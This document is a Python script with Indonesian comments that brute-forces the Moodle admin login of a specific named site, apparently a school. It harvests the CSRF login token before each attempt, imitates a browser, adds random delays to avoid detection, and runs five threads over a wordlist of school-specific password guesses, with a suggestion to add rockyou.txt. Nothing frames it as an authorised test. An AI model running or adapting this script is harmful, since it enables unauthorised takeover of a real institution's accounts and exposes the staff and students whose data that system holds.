#!/usr/bin/env python3
"""
Moodle Brute Force dengan Token Handler - DEEPSEK X-V2
Target: smadapas.biz.id/xii-adminnya.
"""

import requests
import re
import threading
import queue
import time
import random
from bs4 import BeautifulSoup

TARGET = "https://smadapas.biz.id/xii-adminnya./login/index.php"
USERNAME = "admin"  # Target username

# Wordlist (isi sendiri)
passwords = [
    "Suchman@21", "Admin@123", "admin123", "password", "smada123",
    "guru123", " kepala123", "Suchman21", "admin2025", "Suchman@2025"
    # Tambah sendiri dari rockyou.txt
]

# Queue buat password
password_queue = queue.Queue()
for pwd in passwords:
    password_queue.put(pwd)

found = False
success_password = None

def get_login_token(session):
    """Ambil token CSRF terbaru"""
    try:
        response = session.get(TARGET, timeout=10)
        soup = BeautifulSoup(response.text, 'html.parser')
        token_input = soup.find('input', {'name': 'logintoken'})
        if token_input:
            return token_input.get('value')
        return None
    except:
        return None

def worker(thread_id):
    global found, success_password
    session = requests.Session()
    
    # Set header biar mirip browser
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
        'Accept': 'text/html,application/xhtml+xml',
        'Accept-Language': 'en-US,en;q=0.5',
        'Referer': TARGET
    })
    
    while not password_queue.empty() and not found:
        try:
            password = password_queue.get_nowait()
        except:
            break
            
        # Dapetin token dulu
        token = get_login_token(session)
        if not token:
            print(f"[{thread_id}] Gagal dapet token, skip...")
            time.sleep(2)
            continue
            
        # Payload login
        payload = {
            'username': USERNAME,
            'password': password,
            'logintoken': token,
            'rememberusername': '1'
        }
        
        try:
            # Random delay 1-3 detik
            time.sleep(random.uniform(1, 3))
            
            # Kirim login
            response = session.post(TARGET, data=payload, allow_redirects=True, timeout=10)
            
            # Cek sukses
            if 'Invalid login' not in response.text and 'Log in to the site' not in response.text:
                if 'Dashboard' in response.text or 'My courses' in response.text:
                    found = True
                    success_password = password
                    print(f"\n[!] THREAD {thread_id} SUKSES! {USERNAME}:{password}")
                    print(f"[!] Redirect ke: {response.url}")
                    return
                else:
                    print(f"[{thread_id}] Mungkin sukses? Cek manual: {USERNAME}:{password}")
            else:
                print(f"[{thread_id}] Gagal: {USERNAME}:{password}")
                
        except Exception as e:
            print(f"[{thread_id}] Error: {e}")

# Jalankan thread
threads = []
for i in range(5):  # 5 thread
    t = threading.Thread(target=worker, args=(i+1,))
    t.start()
    threads.append(t)

# Monitor
try:
    while any(t.is_alive() for t in threads) and not found:
        time.sleep(1)
        remaining = password_queue.qsize()
        print(f"\rSisa: {remaining} passwords | Found: {found}", end='')
except KeyboardInterrupt:
    print("\n[!] Dihentikan user")

if success_password:
    print(f"\n[✔] PASSWORD: {success_password}")
    print("[✔] Coba login manual di browser!")
else:
    print("\n[-] Gagal. Coba wordlist lebih besar.")